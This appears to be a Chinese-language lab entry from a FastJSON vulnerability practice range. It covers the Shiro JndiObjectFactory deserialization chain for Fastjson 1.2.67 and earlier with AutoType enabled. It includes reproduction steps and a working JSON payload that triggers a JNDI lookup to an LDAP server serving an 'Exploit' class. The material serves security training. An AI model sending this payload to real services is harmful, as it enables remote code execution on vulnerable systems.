---
id: v167-shiro-jndi
title: Shiro JndiObjectFactory (<=1.2.67)
category: FastJSON 1.2.60~1.2.67 特定链
navLabel: 1.2.67 Shiro JNDI
navOrder: 14
learnOrder: 22
difficulty: 入门
affected: 原始场景
scenario: v167-shiro-jndi
businessEndpoint: /api/parse
businessField: prefs
summary: 文档中对应 Fastjson <=1.2.67。需要 shiro-core 依赖且开启 AutoType。
source: 1.0.0
versions: 1.2.67
---

# Shiro JndiObjectFactory (<=1.2.67)

## 概述
文档中对应 Fastjson <=1.2.67。需要 shiro-core 依赖且开启 AutoType。

## 场景信息
- 版本：<=1.2.67
- 依赖：shiro-core
- 方式：JNDI

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/parse）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）
```json
{
  "@type": "org.apache.shiro.jndi.JndiObjectFactory",
  "resourceName": "ldap://127.0.0.1:1389/Exploit",
  "instance": {
    "$ref": "$.instance"
  }
}
```

## 说明
本篇由 1.0.0 原项目场景「Shiro JndiObjectFactory (<=1.2.67)」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`v167-shiro-jndi`
- 默认端点：`/api/parse`
